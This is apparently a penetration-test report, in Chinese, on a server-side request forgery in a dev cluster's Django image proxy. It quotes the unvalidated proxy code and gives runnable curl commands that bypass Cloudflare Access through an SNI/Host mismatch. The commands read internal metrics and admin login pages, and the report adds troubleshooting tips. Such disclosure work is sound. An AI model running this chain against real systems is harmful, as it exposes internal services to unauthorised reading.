# dev 集群图片代理 GET-SSRF → 内网管理面匿名可读（data-core / risk-insights）

## 1. 链路

```
攻击机 --TLS(SNI=og-cms.mt-dev.ue2.<brand>.pro)--> dev ALB <DEV_ALB_IP>:443
        HTTP Host: beta.<brand>.com        （覆盖 CF Access 保护的业务域名）
   → dev 集群共享 Django 实例（被 CF Access 只在边缘保护，源站不校验来源）
   → GET /cdn/images/<任意hash>/?url=<内网URL>
   → 视图内 requests.get(original_url, timeout=10)
   → 目标 VPC 内网 10.65.x：data-core.mt-dev / risk-insights.mt-dev
   → 上游 200 时原样回显 body（Content-Type 也透传）
```

源码（apps/monkeytilt__views.py:848 一带）：

```python
def image_proxy_view(request, image_hash):
    original_url = cache.get(f"image_proxy_url_{image_hash}") or request.GET.get("url")
    resp = requests.get(original_url, timeout=10)          # 无协议/host/RFC1918 校验
    if resp.status_code == 200:                            # 只有 200 才透传
        return HttpResponse(resp.content, content_type=resp.headers.get("Content-Type"))
    raise Http404(f"Page not found at /cdn/images/{image_hash}/")
```

- 不转发 Cookie / Authorization；
- 不跟随/不暴露非 200：上游 404、500、302 全变成本地 404；
- `<hash>` 仅是缓存键，任意随机 hex 即可。

## 2. 前置条件

1. 已定位 dev 集群 ALB 的 IP，且手上有一个该 ALB 证书覆盖的域名做 SNI
   （本例：`<DEV_ALB_IP>`、SNI `og-cms.mt-dev.ue2.<brand>.pro`）。
2. Host 头写被 Cloudflare Access 保护的业务域名（本例 `beta.<brand>.com`）。
3. 图片代理实例与目标内网服务同处 dev VPC，可解析 `*.mt-dev.ue2.<brand>.pro` 并路由到 10.65.x。
4. 执行机若有系统代理，**必须** `--noproxy '*'`。
5. 全程零凭据、零 Cookie。

## 3. 复现

### 0) 基线：确认入口可用（SSRF 原语）
```bash
ALB=<DEV_ALB_IP>
SNI=og-cms.mt-dev.ue2.<brand>.pro
HOST=beta.<brand>.com
R=$(openssl rand -hex 8)

curl -sk --noproxy '*' --resolve $SNI:443:$ALB -H "Host: $HOST" \
  -w '\n%{http_code} %{content_type} %{size_download}\n' -G \
  --data-urlencode 'url=https://example.com/' \
  "https://$SNI/cdn/images/$R/"
# 期望 200 text/html，正文为 example.com 页面
```

### 1) 内网管理面 metrics（data-core）
```bash
curl -sk --noproxy '*' --resolve $SNI:443:$ALB -H "Host: $HOST" -G \
  --data-urlencode 'url=http://data-core.mt-dev.ue2.<brand>.pro/metrics' \
  "https://$SNI/cdn/images/$R/" -o dc_metrics.txt \
  -w '%{http_code} %{content_type} %{size_download}\n'
# 实测：200 text/plain 96922B
#   含 django_http_requests_total_by_view_*
#      data_core_api_key_request_duration_*
#      data_core_api_keys_active_total{pid="..."} 0.0
```

### 2) 管理端登录页：判断鉴权方式
```bash
curl -sk --noproxy '*' --resolve $SNI:443:$ALB -H "Host: $HOST" -G \
  --data-urlencode 'url=http://data-core.mt-dev.ue2.<brand>.pro/admin/login/' \
  "https://$SNI/cdn/images/$R/" -o dc_admin.html \
  -w '%{http_code} %{size_download}\n'
# 实测：200 33077B，<title>MonkeyTilt - Sign In</title>（Okta OIDC 登录页）
#     => 生产同名系统由 Okta 门禁，dev 副本无门禁但对公网可见

curl -sk --noproxy '*' --resolve $SNI:443:$ALB -H "Host: $HOST" -G \
  --data-urlencode 'url=http://risk-insights.mt-dev.ue2.<brand>.pro/admin/login/' \
  "https://$SNI/cdn/images/$R/" -o ri_admin.html \
  -w '%{http_code} %{size_download}\n'
# 实测：200 12602B，<title>Log in | Risk Insights</title>
#     含 csrfmiddlewaretoken + username/password 表单
#     => 本地 Django admin 登录面存在（弱口令面），但本通道无法 POST
```

### 3) 边界对照（必做）
```bash
curl -sk --noproxy '*' --resolve $SNI:443:$ALB -H "Host: $HOST" -G \
  --data-urlencode 'url=http://risk-insights.mt-dev.ue2.<brand>.pro/metrics' \
  "https://$SNI/cdn/images/$R/" -w '\n%{http_code} %{size_download}\n'
# 实测：404，body = 代理自身 "Page not found at /cdn/images/<hash>/"
#     => 上游非 200 一律被代理吞成 404
```

## 4. 判据

| 现象 | 结论 |
|---|---|
| url=example.com → 200 且正文是 example.com 页面 | 服务端确实出站并回显，SSRF 成立 |
| 内网 url → 200 且返回该服务独有内容（指标名 / 登录页 title） | dev VPC 内网可达 |
| 内网 url → 404 且 body 含 `Page not found at /cdn/images/` | 上游非 200 或被代理吞掉，**不能**据此判定服务不存在 |
| 200 但正文是 Sign In / Log in 页 | 只证明「管理面存在 + 鉴权方式」，**未**取得会话或配置 |

## 5. 影响与边界（如实记录）

- 可读：data-core 的 `/metrics`（暴露视图级请求量与 API key 使用/活跃数指标）、
  data-core `/admin/login/`（Okta SSO 登录页）、risk-insights `/admin/login/`
  （本地 Django admin 表单，含 CSRF token，弱口令面存在）。
- 不可读：DEBUG 500/404 技术错误页（上游非 200 不透传）、任何需要 POST 的动作
  （登录、CSRF 提交），因为本通道 GET-only；也不转发 Cookie/Authorization。
- 结论：仅构成「dev 副本管理面匿名暴露 + 情报泄露」，未能取得会话/API key。

## 6. 失败常见原因

1. 没加 `--noproxy '*'` —— 请求回到 Cloudflare 边缘，永远看到 Access 登录页（最高频）。
2. SNI / Host 混用：SNI 必须是该 ALB 证书覆盖的域名，Host 才是业务域名，两者故意不同。
3. 上游返回 302/401/500 → 代理一律 404；换路径或换服务，不要当成"路径不存在"。
4. `url` 未做 URL 编码导致 `&` 截断查询串（用 `-G --data-urlencode`）。
5. hash 命中 md5(url) 旧缓存 → 每次换随机 hex。
6. 用 IP 直连内网或打 169.254.169.254 —— 常被网络策略拦，优先用内网域名。
